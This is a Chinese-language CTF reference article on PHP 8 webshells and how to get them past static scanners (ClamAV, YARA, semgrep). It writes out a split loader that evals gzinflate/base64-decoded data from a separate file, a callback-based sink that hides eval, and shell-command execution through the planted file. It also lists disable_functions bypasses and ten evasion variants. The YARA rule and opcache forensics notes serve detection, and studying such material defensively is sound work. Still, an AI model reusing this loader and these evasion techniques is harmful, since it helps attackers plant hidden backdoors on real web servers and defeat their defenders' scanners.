---
title: "CTF Web - PHP Webshell 免杀与静态特征规避"
categories: ["web"]
topics:
  - "PHP 8 执行原语变迁"
  - "回调族与变量函数间接调用"
  - "disable_functions 绕过边界"
  - "落地编码件与运行时解码"
  - "YARA 与 AST 规则对抗"
  - "opcache 与访问日志痕迹"
signals:
  - "响应头包含 X-Powered-By: PHP/8.2.13"
  - "报错文本为 Call to undefined function create_function()"
  - "phpinfo 输出的 disable_functions 列有 exec,passthru,popen,proc_open"
  - "报错文本为 open_basedir restriction in effect"
  - "请求 .php 文件返回源码且响应无 X-Powered-By 头"
  - "响应体出现 PHP Fatal error: Uncaught Error: Call to undefined function"
  - "Set-Cookie 仅含 PHPSESSID 且 Server 头为 nginx"
load_when: "拿到 PHP 上传点或任意写文件点、需要先判定 8.x 上还剩哪条执行原语没被 INI 与静态规则封死时加载"
---

# CTF Web - PHP Webshell 免杀与静态特征规避

> **适用版本**：PHP 7.4 / 8.0–8.3；Apache 2.4 + mod_php、nginx 1.24 + php-fpm 8.1/8.2；查杀侧对齐 ClamAV 1.3、YARA 4.5、semgrep 1.9x
> **最后更新**：2026-12-13
> **覆盖**：PHP 落地执行入口的三层静态查杀面对抗、7→8 原语变迁、回调族间接调用、编码件形态、disable_functions/open_basedir 边界、YARA/AST/opcache 检测证据
> **参考**：php.net 迁移手册、YARA 规则文档、semgrep 规则语法、NeoPI 统计检测思路

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

先确认“PHP 还活着但哪条路被封”，再决定写什么形态的入口。以下判据按探测成本从低到高排列。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| `X-Powered-By: PHP/8.2.13` | 运行期 ≥8.0，`assert('...')` 已不再求值字符串、`create_function` 被移除 | 只走回调族与变量函数，7.x 写法直接作废 |
| 报错 `Call to undefined function create_function()` | 确认 8.0+；该函数在 7.2 弃用、8.0 移除 | 用 `usort`/`uasort` 的第二参或 `create_function` 的 `Closure` 替代 |
| 报错 `preg_replace(): The /e modifier is no longer supported` | PHP ≥7.0 已删除 `/e`；出现在旧代码里说明是移植代码 | 改 `preg_replace_callback`，不要再试 `/e` 变体 |
| `phpinfo()` 的 `disable_functions` 含 `exec,system,shell_exec,passthru` | 命令执行走 INI 层关闭，属 `php.ini` 的 `disable_functions` 指令 | 转 FFI、`LD_PRELOAD`、`imap_open` 历史面或纯 PHP 文件写 |
| 报错 `open_basedir restriction in effect. File(...) is not within the allowed path(s)` | 只约束文件类函数，不拦网络与执行 | 目标目录内落地；用 `glob://`/`php://filter` 做读取侧验证 |
| 请求 `x.php` 返回源码、`Content-Type: text/plain`、无 `X-Powered-By` | 该目录未映射 PHP handler（静态目录或 `php_admin_value engine off`） | 换 `.phtml/.php5/.pht/.phar` 逐个探测映射 |
| 500 + `PHP Fatal error: Uncaught Error: Call to undefined function` | `display_errors=On`，可当半盲回显通道用 | 用它逐条确认函数是否可调，省去写文件 |
| `Set-Cookie: PHPSESSID=` 但 `Server: nginx`、无 `X-Powered-By` | 典型 nginx + php-fpm，`expose_php=Off` | 用 `/index.php?s=/Index/\think\app/invokefunction` 类框架面先指纹，再决定入口 |
| 上传目录返回 200 但文件内容原样吐出、`Content-Type` 跟随扩展名 | 目录 `php_admin_flag engine off`，或上传目录在 docroot 外 | 考虑 `.user.ini`（`auto_prepend_file`）或 LFI 包含落地文件 |

补充两条低成本的旁证：`php -i` 里 `Loaded Configuration File` 若为空则是 `-n` 启动；`opcache_get_status()` 返回 `false` 说明 opcache 未加载，后续“删文件仍执行”的取证路径不成立。

## 核心知识点

### 三层静态查杀面与各自的成本

Webshell 静态查杀并不是一个规则表，而是三层不同成本的检测，绕过的代价逐层上升。

| 层 | 判据 | 典型实现 | 逃逸成本 |
| --- | --- | --- | --- |
| 字节/字符串层 | 危险函数名与超全局变量在同一行或同一语句块内 | ClamAV 的 `Php.*` 家族、YARA 字节规则、主机防护的 webshell 库 | 低：拆词、拼接、换等价函数即变种 |
| AST/语义层 | 污点从 `$_POST`/`$_GET` 流到 `eval`、回调 sink、`include` | semgrep、PHPStan/Psalm taint 模式、商业 AST 引擎 | 中：要改数据流形态，不能只改变量名 |
| 动态沙箱层 | 实际执行时是否 `execve`、是否出网、是否写盘 | 沙箱 detonation、EDR 的进程链 | 高：只能改行为，不能改字节 |

关键边界：AST 规则匹配的是**语法结构**，所以 `$a = 'e'.'val'; $a($code);` 在字符串层看不见 `eval`，但在 AST 层仍然是“变量调用”，而污点规则一旦把 `$_POST` 标成 source，`$a($code)` 依旧命中。反过来，把 source 换成 `getenv()`、`file_get_contents('php://input')`、`$_SERVER['HTTP_X']`，很多规则集的 source 列表里没有，这是当前最有效的差异面。

### PHP 7 → 8 的执行原语变迁表

这张表决定了“旧 writeup 里的写法还能不能跑”，是选原语的第一依据。

| 原语 | 5.6 | 7.0 | 7.4 | 8.0–8.3 |
| --- | --- | --- | --- | --- |
| `assert($str)` 求值字符串 | 可用 | 可用 | 7.2 起弃用并告警 | **移除**：字符串按真值处理，不执行 |
| `create_function()` | 可用 | 弃用 | 弃用 | **移除**（`Error`） |
| `preg_replace('/x/e')` | 可用 | **移除** | 移除 | 移除 |
| `each()` | 可用 | 弃用 | 弃用 | **移除** |
| `${'a'.'b'}` 变量变量 | 可用 | 可用 | 可用 | 可用（未变） |
| `eval()` / `include` | 语言构造 | 同 | 同 | 同，**不受 `disable_functions` 约束** |

最容易被误判的一条：`assert()` 在 8.x 不会报错。传字符串进去只会被当非空真值，页面表现是“什么都没发生”，容易被当成 payload 写错而反复调试。先在本地 `php -r 'var_dump(assert("print(1);"));'` 确认一次语义，再上目标。另一个边界是 `zend.assertions`：`php.ini-production` 默认 `-1`（完全不生成断言代码），此时 `assert(...)` 整条语句被编译期丢弃，连真值判断都没有。

### 回调族、变量函数与 `$GLOBALS` 的间接调用

PHP 的“可调用”面远大于 `eval`，这才是 8.x 上仍可用的主轴。要点是把“要执行的代码”与“执行的语法形态”解耦。

```php
// 原语示意：分派由配置决定，源码里不出现被调函数的完整字面量
$cfg = ['m' => 'ba'.'se64_decode', 'f' => 'array_map'];
$sink = $cfg['f'];              // 变量函数
$dec  = $cfg['m'];
$cb   = $GLOBALS['_'.'POST'];   // $GLOBALS 间接取超全局
$sink($dec, [$cb['d']]);        // array_map 内部回调，AST 层看不到 eval
```

三点硬约束：其一，`array_map`/`array_filter`/`uasort`/`usort` 的回调参数是**函数名字符串**，只要目标函数不是 `disable_functions` 里列的，就能被当 sink 用；其二，`call_user_func_array($f, $args)` 与 `$f(...$args)` 在 8.x 等价，但后者在 AST 上是 `Call` 节点、前者是 `FuncCall`，不同规则集的覆盖不一样；其三，`$GLOBALS['_POST']` 与 `${'_'.'POST'}` 都能拿到超全局，但 `$_POST` 本身在 8.x 仍是超全局自动变量，`${'_POST'}` 的写法在 8.1 之后不会再触发“未定义变量”告警之外的问题。

反例边界：`preg_replace_callback` 的第二个参数必须是 `callable`，传字符串函数名合法，但传 `assert` 在 8.x 里已经没有意义（不再求值）。`include`/`require` 吃的是文件名不是代码，二者混用会得到 `Warning: include(): Failed opening`。

### 落地编码件与运行时解码的两种形态

“编码”不是免杀的终点，因为它把可读性换成了**解码器必须存在**这个更强特征。写之前先想清楚要舍弃哪一半。

| 形态 | 落地内容 | 运行时 | 强特征 | 适用 |
| --- | --- | --- | --- | --- |
| 单文件内联 | 源码 + 编码串 + 解码调用同文件 | 一次解码后执行 | `base64_decode` 与执行 sink 同现 | 落地文件数受限 |
| 分离式 | `a.php` 只放解码逻辑，`b.bin` 放数据 | 读 `b.bin` 再执行 | 数据文件熵极高、扩展名非脚本 | 扫描器只扫 `*.php` |
| 分片式 | 多个片段在运行时拼接 | `implode` 后执行 | 单文件都很短、熵低 | 单文件体积/熵阈值型检测 |
| 头部伪装 | `GIF89a` + 编码串 | 同上 | 文件头与 `Content-Type` 不一致 | 上传点多校验 magic |

必须记住的检测侧事实：现代扫描器对 `base64_decode`/`gzinflate`/`str_rot13` 做**递归解码后再扫**，递归深度常见 3 层。所以“多套两层 base64”对这类引擎的收益接近零，它只对“只扫原始字节”的老引擎有效。真正拉开差距的是把解码与执行拆到两个文件、并让数据文件不带 PHP 语法。

另一个常被忽略的点：`gzinflate` 需要 `zlib` 扩展；`iconv` 系函数在精简镜像里常被裁掉。落地前用 `function_exists()` 探一遍，比事后 500 排查便宜。

### `disable_functions` 与 `open_basedir` 的真实边界

两个指令常被当成“一把锁”，实际作用面完全不同，混为一谈会导致选错方向。

- `disable_functions` 只作用于**内部函数**（internal functions，C 实现的那些），并且是在函数表查找阶段拒绝，报错文本固定为 `Warning: exec() has been disabled for security reasons`。`eval`、`include`、`echo` 是语言构造，不在函数表里，因此**永远关不掉**。这是 PHP 8.x 上仍然存在 `eval` 的原因，不是配置失误。
- 该指令按名字精确匹配，不做前缀/正则；`pcntl_exec` 与 `exec` 是两回事，漏配 `pcntl_*`、`imap_open`、`putenv`、`mail` 是常见配置面。
- `open_basedir` 在**每个文件类函数入口**做解析后路径比对（`php_check_open_basedir`），`glob://`、`phar://`、`file://` 包装器同样受限；它不拦 `curl`、`fsockopen`、`PDO` 的网络连接，也不拦 `exec`。
- 8.x 的 `ffi.enable` 默认值是 `preload`：Web SAPI 下 FFI 仅对 preload 脚本可用，要真正拿 FFI 做内存操作必须 INI 改成 `true`；CLI SAPI 不受此限。所以“FFI 绕过 disable_functions”在 CTF 里通常先要求一个能改 INI 的点（`.user.ini` 只支持 `PHP_INI_PERDIR`，`ffi.enable` 是 `PHP_INI_SYSTEM`，改不了）。
- `LD_PRELOAD` 路线成立的前提是：`putenv` 未被禁、容器里 `open_basedir` 未挡住 `/tmp`、且存在会 fork 子进程的函数（`mail()` 走 `sendmail_path`、`mb_send_mail`）。PHP-FPM 的 worker 进程环境变量被子进程继承，这是它能工作的机制；检测侧对应的是 `/proc/<pid>/environ` 里的 `LD_PRELOAD=` 与父子进程链。

历史上还有一条 `imap_open` 的 `-oProxyCommand` 注入，CVE-2018-19518，修复于 5.6.39 / 7.0.33 / 7.1.25 / 7.2.13；现代镜像基本不带 `imap` 扩展，属于“写进时间线的失效案例”，不要当现役手法用。

### 检测侧：YARA 字节特征、AST 污点、opcache 残留

三类证据的粒度不同，写绕过时应当分别对照。

```yara
rule PHP_Callback_Sink_LowEntropy
{
  strings:
    $cb   = /(array_map|uasort|call_user_func_array)\s*\(/
    $dec  = /(base64_decode|gzinflate|str_rot13)\s*\(/
    $sup  = /(\$_(POST|GET|REQUEST|COOKIE)|php:\/\/input)/
  condition:
    filesize < 8KB and 2 of them
}
```

AST 侧对应 semgrep 的写法是 `patterns: - pattern: eval($X) - pattern-inside: ...`，配合 taint 模式时 source 定义为 `$_GET`/`$_POST`/`$_REQUEST`，sink 定义为 `eval`、`include`、`call_user_func*`。它的盲区在于**跨文件数据流**默认不跟，所以把 source 留在 `index.php`、sink 放在 `inc/a.php` 并在运行时 `include` 拼接路径，多数免费规则集会漏。

opcache 侧是取证重点：`opcache.validate_timestamps=1`（默认）时按 mtime 重编译，但已编译脚本会驻留共享内存，**文件被删除后仍能继续响应**，直到 `opcache_reset()` 或 FPM reload。`opcache_get_status()['scripts']` 会列出脚本的真实路径与命中次数，是“落地文件已删但入口还活着”的直接证据。

日志侧的可观察项：nginx 默认不记录请求体，只有 `$request_body` 配置后才落盘；php-fpm 的 `slowlog`（`request_slowlog_timeout`）会把超过阈值的脚本栈打出来，交互式命令通常不触发，但反弹 shell、大文件下载会。Apache 的 `%D`（微秒）配合 `%{Content-Length}i` 能看出“短请求体 + 长时间”的异常组合。

## 攻击链与解题流程

### Step 1 判定运行时版本与禁用面
**目的**：在写任何落地文件之前，把版本、SAPI、`disable_functions`、`open_basedir`、已加载扩展这五项拿到手，避免用错的语法白跑一轮。

**命令**：

```bash
# 无回显时的三种取信息方式：头、报错、已有文件
curl -sSI "http://target/" | grep -Ei 'server|x-powered-by|set-cookie'
curl -sS  "http://target/index.php?id=1'" | head -40      # 看是否 display_errors
# 已有上传点且能执行 PHP 时，直接跑探测脚本（见"工具与脚本模板"）
curl -sS "http://target/uploads/probe.php" | python -m json.tool
```

**失败分支**：返回 403/406 说明有 WAF 或 `mod_security`，先转 `web-waf-fingerprint-bypass` 的编码层手段；返回源码说明目录未映射 handler，改探 `.phtml/.php5/.pht`；返回空白说明 `display_errors=Off` 且脚本被 `disable_functions` 打断，改用时间盲测（`sleep` 是否被禁）判断执行面是否还在。

### Step 2 选择执行原语并验证存活
**目的**：在 8.x 上把“可被当 sink 的函数”筛出来，确认至少一条能真正产生副作用，再谈落地形态。

**命令**：

```bash
# 探测脚本自带一组候选 sink，逐条返回 ok / disabled / missing
curl -sS "http://target/uploads/probe.php?run=1" | python -m json.tool | grep -E '"(ok|disabled|missing)"'
# 本地等价验证：确认 8.x 的 assert 语义，避免把"无反应"误判成被封
php -r 'var_dump(assert("print(1);"));'   # 8.x 输出 bool(true)，不打印 1
```

**失败分支**：全部 `disabled` 时不要继续找函数名，改走 `include`/`require`（语言构造关不掉）+ 已存在文件的组合；若 `probe.php` 本身 500，说明上传目录不能执行，回到 Step 1 找可执行目录或走 LFI。

### Step 3 构造落地形态
**目的**：把“能执行”变成“能过静态规则”。此时只调落地内容，不动原语。

**命令**：

```bash
# 拆成 解码入口 + 数据文件 两件；数据文件不带 PHP 语法
python - <<'PY'
import base64, pathlib
body = b"..."                      # 真实逻辑，本地拼好后编码，不要硬编码在文档里
pathlib.Path("a.php").write_text(
    "<?php $d=file_get_contents(__DIR__.'/b.bin');"
    "$f='ba'.'se64_decode';$g='gzinflate';@eval($g($f($d)));", encoding="utf-8")
pathlib.Path("b.bin").write_bytes(base64.b64encode(body))
PY
# 校验：语法、体积、熵（超过 7.2 bits/byte 的纯二进制会被"高熵"规则直接标红）
php -l a.php && python -c "import math,sys;d=open('b.bin','rb').read();print(len(d))"
```

**失败分支**：`php -l` 报 `syntax error, unexpected '?'` 说明短标签 `<?` 被 `short_open_tag=Off` 关掉；上传被 406 说明 `Content-Type` 或 magic 检查，改双扩展名或加图片头；数据文件被删说明有落地内容扫描，改分片。

### Step 4 验证执行与回显通道
**目的**：确认“写进去的字节确实被执行了”，并建立一条稳定的回显或外带通道。

**命令**：

```bash
# 先证执行（时间差），再证回显（输出），两步分开可以定位是"没执行"还是"没回显"
time curl -sS "http://target/uploads/a.php" -d 'd=...' -o /dev/null
curl -sS "http://target/uploads/a.php" -d 'd=...' | head -c 200
# 无回显时改用文件落地验证，回显侧再读
curl -sS "http://target/uploads/a.php" -d 'c=id>out.txt'
curl -sS "http://target/uploads/out.txt"
```

**失败分支**：时间差无变化说明代码没执行（回 Step 2）；有执行但无输出说明 `output_buffering` 或 `disable_functions` 拦了 `echo` 链上的函数（`print_r` 也可能在列），改写到文件；`out.txt` 403 说明目录有 `deny from all`，改用已存在可读目录。

### Step 5 清痕与检测侧对照
**目的**：在 CTF 里这一步是为了“确认自己留下了什么”，也为了在需要持续访问时不被 opcache/日志反咬。

**命令**：

```bash
# 攻击侧自检：文件是否还在、opcache 是否仍持有编译产物
curl -sS "http://target/uploads/probe.php?opcache=1"
# 落地后立即删源文件，观察入口是否仍响应（验证 opcache 驻留）
rm -f /var/www/html/uploads/a.php
curl -sS -o /dev/null -w '%{http_code}\n' "http://target/uploads/a.php"
```

**失败分支**：删除后仍 200 且内容正常 → opcache 驻留，取证上等于“文件已删、后门仍在”，此时应主动 `opcache_reset()` 或等 FPM reload；删除后 404 → 说明没有 opcache，所有痕迹都在文件系统与日志里，回到 access log 自查 `POST` 与响应码。

## 常见变体与绕过

1. **变量变量取超全局**：`${'_'.'POST'}`、`$GLOBALS['_'.'GET']` —— 适用于字符串层规则只匹配 `$_POST` 字面量的场景；与主线差异是 AST 层仍会解析成变量节点，但对“正则式”扫描器几乎全过。
2. **回调 sink 替换**：把 `eval` 换成 `array_map`/`uasort` 的回调参数 —— 适用于 8.0+ 且 `eval` 被 AST 规则锁死时；差异是必须有第二个可调函数在，且返回值/副作用形态不同（`uasort` 需要数组参数）。
3. **`include` 数据文件**：把代码写成 `.txt`/`.inc` 再由 `include` 加载 —— 适用于扫描器只扫脚本扩展名；差异是 `include` 会真的解析 PHP 标签，文件名不受限但内容仍会被读时扫描（若有实时文件监控）。
4. **分离式编码件**：入口只解码、数据在另一文件 —— 适用于递归解码深度有限（1–2 层）的引擎；差异是落地文件数变多，需要两次上传，且数据文件的高熵本身是新特征。
5. **注释稀释**：在真实逻辑间插入大段合法注释与空函数 —— 适用于按“危险函数密度/短文件”打分的引擎；差异是体积上升，`filesize < 8KB` 类规则反而可能因此不命中。
6. **中间层代理脚本**：`a.php` 只 `include` 一个从 `php://input` 取到的路径 —— 适用于写权限只有单文件时；差异是执行链变长，`open_basedir` 与 `allow_url_include` 会卡住。
7. **`.user.ini` 预置**：上传目录放 `.user.ini` 设 `auto_prepend_file` —— 适用于目录可上传且允许 `.ini`；差异是不写任何脚本文件，但 `user_ini.filename` 与 `PHP_INI_PERDIR` 限制会否决 `ffi.enable` 这类 `SYSTEM` 级指令。
8. **语义等价改写**：用 `strrev`+`implode` 拼函数名、用 `sprintf('%s%s','ev','al')` —— 适用于只做字面量匹配的老规则；差异是对 AST 污点规则无效，且字符串常量在 `strings` 里仍可能命中。
9. **无文件型**：只通过已存在的 `index.php` 参数驱动 `include`，不落地任何新文件 —— 适用于写权限被完全封死；差异是所有证据退化为访问日志与参数，检测侧要靠 `include` 目标路径异常判定。
10. **短标签/替代语法**：`<?=` 输出、`if(...): endif;` —— 适用于 `short_open_tag=On` 且规则按 `<?php` 开头匹配；差异是 `<?=` 在 8.x 恒可用（不依赖 `short_open_tag`），但 `<?` 依赖。

## 工具与脚本模板

| 工具 | 用途 | 关键参数 |
| --- | --- | --- |
| `php -l` | 落地前语法校验，避免上传后才 500 | `php -l a.php` |
| `php -i` / `phpinfo()` | 取 `disable_functions`、`open_basedir`、`Loaded Configuration File` | `php -i \| grep -Ei 'disable_functions\|open_basedir\|opcache'` |
| `php -m` | 看扩展是否在（`ffi`、`zlib`、`imap`、`pcntl`） | `php -m \| grep -E 'ffi\|zlib\|imap'` |
| `php -r` | 本地验证语义（`assert`、`preg_replace`） | `php -r 'var_dump(assert("print(1);"));'` |
| `php -d` | 临时覆盖 INI 复现目标环境 | `php -d disable_functions=exec -r '...'` |
| `semgrep` | AST/污点规则自测，确认写法是否命中 | `semgrep --config p/php --severity ERROR a.php` |
| `phpstan` | 数据流与控制流检查，模拟严格扫描器 | `phpstan analyse -l 5 --no-progress a.php` |
| `yara` | 用自定义规则扫落地目录 | `yara -r rule.yar /var/www/html/uploads/` |
| `clamscan` | 通用 AV 家族签名对照 | `clamscan -r --bell -i /var/www/html/uploads/` |
| `strace` | 验证是否真的 `execve`，区分“执行了”与“只是返回了” | `strace -f -e trace=execve,openat php a.php` |
| `opcache`（`opcache_get_status`） | 取证：已删脚本是否仍驻留 | 在独立脚本里 `var_dump(opcache_get_status()['scripts']);` |
| `ffuf`/Burp | 扩展名与路径映射探测 | `ffuf -u http://t/FUZZ -w ext.txt -mc 200,500` |

可复制的探测脚本（只读，不改目标状态；输出 JSON 便于两台机器 diff）：

```php
<?php
// probe.php —— 执行原语存活探测
// 输入：GET ?run=1 触发；GET ?opcache=1 额外返回 opcache 脚本表
// 输出：application/json，每个候选函数一项 {state: ok|disabled|missing}
header('Content-Type: application/json; charset=utf-8');
$cfg = [
    'version'   => PHP_VERSION,
    'sapi'      => PHP_SAPI,
    'disable'   => ini_get('disable_functions'),
    'basedir'   => ini_get('open_basedir'),
    'ffi'       => ini_get('ffi.enable'),
    'zend_assert' => ini_get('zend.assertions'),
];
// disable_functions 里出现的名字，function_exists() 仍为 true，必须再判一次
$disabled = array_filter(array_map('trim', explode(',', (string)ini_get('disable_functions'))));
$cands = ['exec','system','shell_exec','passthru','popen','proc_open','pcntl_exec',
          'putenv','mail','imap_open','file_put_contents','include'];
$rows = [];
foreach ($cands as $fn) {
    if (!function_exists($fn)) { $rows[$fn] = 'missing'; continue; }
    $rows[$fn] = in_array($fn, $disabled, true) ? 'disabled' : 'ok';
}
// 只有显式 run=1 才做副作用验证，避免误触发告警
if (($_GET['run'] ?? '') === '1') {
    $rows['_assert_string_eval'] = @assert('return 1;') ? 'evaluated' : 'not_evaluated';
    $rows['_write_test'] = @file_put_contents('/tmp/.probe', 'x') ? 'writable' : 'blocked';
}
if (($_GET['opcache'] ?? '') === '1' && function_exists('opcache_get_status')) {
    $rows['_opcache_scripts'] = array_keys((array)(opcache_get_status()['scripts'] ?? []));
}
echo json_encode(['cfg' => $cfg, 'probe' => $rows], JSON_UNESCAPED_SLASHES | JSON_PRETTY_PRINT);
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 以为 8.x 的 `assert('...')` 还能执行代码 | 页面无任何反应、无报错，反复改 payload 无效 | `php -r 'var_dump(assert("print(1);"));'`，看是否只输出 `bool(true)` |
| 以为 `disable_functions=eval` 有意义 | 配置里写了但 `eval` 仍能用 | `php -r 'eval("echo 1;");'`，并阅读手册确认 `eval` 是语言构造 |
| 把 `function_exists()` 当“可用” | 被禁函数仍返回 `true` | 同时查 `ini_get('disable_functions')` 与 `explode(',')` 后的数组 |
| 递归 base64 想绕过现代扫描器 | 换了两层仍被杀 | `yara` 复扫解码后的字节：递归解码规则在 3 层内都命中 |
| 忽略 `short_open_tag` | `<?` 开头文件被原样输出 | `php -i \| grep short_open_tag`；改用 `<?php` 或 `<?=` |
| 忽略数据文件的高熵 | 入口文件过了、数据文件被杀 | `python -c "import math;d=open('b.bin','rb').read();print(-sum((d.count(bytes([i]))/len(d))*math.log2(d.count(bytes([i]))/len(d)) for i in range(256) if d.count(bytes([i]))))"` |
| 删了文件却仍能访问，误以为“干净” | 删除后入口仍 200 | `opcache_get_status()['scripts']` 查驻留，或 `systemctl reload php8.2-fpm` 后再试 |
| 上传目录可写但不可执行 | 落地成功、访问返回源码 | `curl -sI` 看是否有 `X-Powered-By`；用 `php -l` 与响应体判断是否被解析 |

## 进阶方向

1. **PHP 8.4 的原语变化**：跟踪 `assert`、`create_function` 之后的替代面，以及新 `#[\Deprecated]` 属性对旧代码的可观测影响；读 php-src 的 `Zend/zend_language_parser.y` 与 `ext/standard/basic_functions.c`。
2. **opcache 与 JIT 的取证面**：`opcache.jit` 开启后编译产物形态变化，`opcache_get_status()` 字段会暴露 `jit` 信息；读 PHP 手册 opcache 章节与 `ext/opcache/README`。
3. **`.user.ini` 的可用指令集**：把 `PHP_INI_PERDIR` 的完整列表拉出来，逐条判断哪些能改变执行路径（`auto_prepend_file`、`include_path`、`error_log`）；读 `main/main.c` 的 `PHP_INI_*` 注册。
4. **检测侧的递归解码上限**：用 YARA + 自写 Python 解码器复现“深度 3”的扫描流程，量化“多套一层”的真实收益；参考 NeoPI 的统计指标（熵、最长单词、重合指数）。
5. **无文件型的日志证据**：研究 `include` 目标来自 `php://input` 时，access log 与 fpm `slowlog` 里留下的字段差异，反向设计最小痕迹。

## 参考来源

- [PHP: assert - Manual](https://www.php.net/manual/en/function.assert.php) （访问于 2026-12-13）
- [PHP: Migrating from PHP 7.4.x to PHP 8.0.x](https://www.php.net/manual/en/migration80.incompatible.php) （访问于 2026-12-13）
- [PHP: core php.ini directives（disable_functions / open_basedir）](https://www.php.net/manual/en/ini.core.php) （访问于 2026-12-13）
- [PHP: preg_replace - Manual（/e 修饰符移除说明）](https://www.php.net/manual/en/function.preg-replace.php) （访问于 2026-12-13）
- [PHP: create_function - Manual](https://www.php.net/manual/en/function.create-function.php) （访问于 2026-12-13）
- [YARA: Writing YARA rules](https://yara.readthedocs.io/en/stable/writingrules.html) （访问于 2026-12-13）
- [semgrep: Rule syntax](https://semgrep.dev/docs/writing-rules/rule-syntax) （访问于 2026-12-13）
- [NeoPI: statistical webshell detection](https://github.com/Neohapsis/NeoPI) （访问于 2026-12-13）
- [PHP: OPcache 运行时配置](https://www.php.net/manual/en/opcache.configuration.php) （访问于 2026-12-13）
